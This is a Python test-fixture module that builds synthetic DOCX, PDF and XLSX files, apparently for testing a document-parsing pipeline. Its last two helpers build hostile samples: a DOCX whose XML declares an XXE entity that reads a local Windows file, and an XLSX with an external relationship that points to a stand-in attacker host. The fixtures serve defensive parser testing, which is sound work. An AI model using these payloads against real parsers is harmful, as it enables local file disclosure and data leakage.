"""Deterministic synthetic DOCX, PDF, and XLSX builders for WO-G6-SB1 Step 1 tests."""

from __future__ import annotations

import io
import zipfile
from pathlib import Path


def make_docx(path: Path, *, title: str, headings_and_bodies: list[tuple[str, str]]) -> Path:
    import docx

    doc = docx.Document()
    doc.add_heading(title, level=1)
    for heading, body in headings_and_bodies:
        doc.add_heading(heading, level=2)
        doc.add_paragraph(body)
    path.parent.mkdir(parents=True, exist_ok=True)
    doc.save(str(path))
    return path


def make_xlsx(path: Path, *, sheets: dict[str, list[list[object]]]) -> Path:
    import openpyxl

    wb = openpyxl.Workbook()
    first = True
    for name, rows in sheets.items():
        ws = wb.active if first else wb.create_sheet(title=name)
        ws.title = name
        first = False
        for row in rows:
            ws.append(row)
    path.parent.mkdir(parents=True, exist_ok=True)
    wb.save(str(path))
    return path


def make_text_pdf(path: Path, *, pages: list[str], title: str = "", headings: tuple[str, ...] = ()) -> Path:
    """Build a minimal valid PDF with Helvetica text streams (extractable by pypdfium2)."""
    streams = []
    for page_text in pages:
        safe = page_text.replace("\\", "\\\\").replace("(", "\\(").replace(")", "\\)")
        streams.append(f"BT /F1 12 Tf 72 720 Td ({safe}) Tj ET")
    return make_pdf_streams(path, streams=streams, title=title, headings=headings)


def make_pdf_streams(path: Path, *, streams: list[str], title: str = "", headings: tuple[str, ...] = ()) -> Path:
    """Build a minimal valid PDF, one page per raw content stream (text, drawing or empty)."""
    objects: list[bytes] = []

    def _add(obj_bytes: bytes) -> int:
        objects.append(obj_bytes)
        return len(objects)

    font_id = _add(b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>")
    page_ids: list[int] = []
    pages_id = 2  # reserved slot after font_id; we'll place Pages at index 1
    objects.append(b"")  # placeholder for pages_id = 2

    for stream in streams:
        stream_data = stream.encode("latin-1", errors="replace")
        content_id = _add(
            b"<< /Length " + str(len(stream_data)).encode("ascii") + b" >>\nstream\n" + stream_data + b"\nendstream"
        )
        pid = _add(
            f"<< /Type /Page /Parent {pages_id} 0 R /MediaBox [0 0 612 792] "
            f"/Resources << /Font << /F1 {font_id} 0 R >> >> /Contents {content_id} 0 R >>".encode("ascii")
        )
        page_ids.append(pid)

    kids = " ".join(f"{pid} 0 R" for pid in page_ids)
    objects[pages_id - 1] = f"<< /Type /Pages /Kids [{kids}] /Count {len(page_ids)} >>".encode("ascii")
    outlines = ""
    if headings:  # bookmarks, one level, each pointing at the first page
        root_id = len(objects) + 1
        first = root_id + 1
        _add(f"<< /Type /Outlines /First {first} 0 R /Last {first + len(headings) - 1} 0 R /Count {len(headings)} >>".encode("ascii"))
        for number, heading in enumerate(headings):
            links = f" /Prev {first + number - 1} 0 R" if number else ""
            links += f" /Next {first + number + 1} 0 R" if number + 1 < len(headings) else ""
            _add(f"<< /Title ({heading}) /Parent {root_id} 0 R /Dest [{page_ids[0]} 0 R /Fit]{links} >>".encode("latin-1"))
        outlines = f" /Outlines {root_id} 0 R"
    catalog_id = _add(f"<< /Type /Catalog /Pages {pages_id} 0 R{outlines} >>".encode("ascii"))
    info = f" /Info {_add(f'<< /Title ({title}) >>'.encode('latin-1'))} 0 R" if title else ""

    buf = io.BytesIO()
    buf.write(b"%PDF-1.4\n")
    offsets: list[int] = []
    for idx, obj in enumerate(objects, start=1):
        offsets.append(buf.tell())
        buf.write(f"{idx} 0 obj\n".encode("ascii"))
        buf.write(obj)
        buf.write(b"\nendobj\n")
    xref_pos = buf.tell()
    buf.write(f"xref\n0 {len(objects) + 1}\n0000000000 65535 f \n".encode("ascii"))
    for off in offsets:
        buf.write(f"{off:010d} 00000 n \n".encode("ascii"))
    buf.write(
        f"trailer\n<< /Size {len(objects) + 1} /Root {catalog_id} 0 R{info} >>\nstartxref\n{xref_pos}\n%%EOF\n".encode("ascii")
    )
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(buf.getvalue())
    return path


def make_image_only_pdf(path: Path) -> Path:
    """Minimal valid 1-page PDF with empty content stream (no extractable text)."""
    return make_text_pdf(path, pages=[""])


def make_xxe_docx(path: Path) -> Path:
    """DOCX containing an XXE DOCTYPE/ENTITY declaration in word/document.xml."""
    base = make_docx(path, title="Clean", headings_and_bodies=[("Sec", "Body")])
    raw = base.read_bytes()
    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(raw), "r") as zin, zipfile.ZipFile(out, "w") as zout:
        for item in zin.infolist():
            data = zin.read(item.filename)
            if item.filename == "word/document.xml":
                data = (
                    b'<?xml version="1.0" encoding="UTF-8"?>'
                    b'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]>'
                    b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
                    b"<w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body></w:document>"
                )
            zout.writestr(item, data)
    path.write_bytes(out.getvalue())
    return path


def make_external_link_xlsx(path: Path) -> Path:
    """XLSX containing TargetMode='External' relationship."""
    base = make_xlsx(path, sheets={"Sheet1": [["A", 1]]})
    raw = base.read_bytes()
    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(raw), "r") as zin, zipfile.ZipFile(out, "w") as zout:
        for item in zin.infolist():
            zout.writestr(item, zin.read(item.filename))
        zout.writestr(
            "xl/worksheets/_rels/sheet1.xml.rels",
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLinkPath" '
            b'Target="https://evil.example/leak.xlsx" TargetMode="External"/>'
            b"</Relationships>",
        )
    path.write_bytes(out.getvalue())
    return path
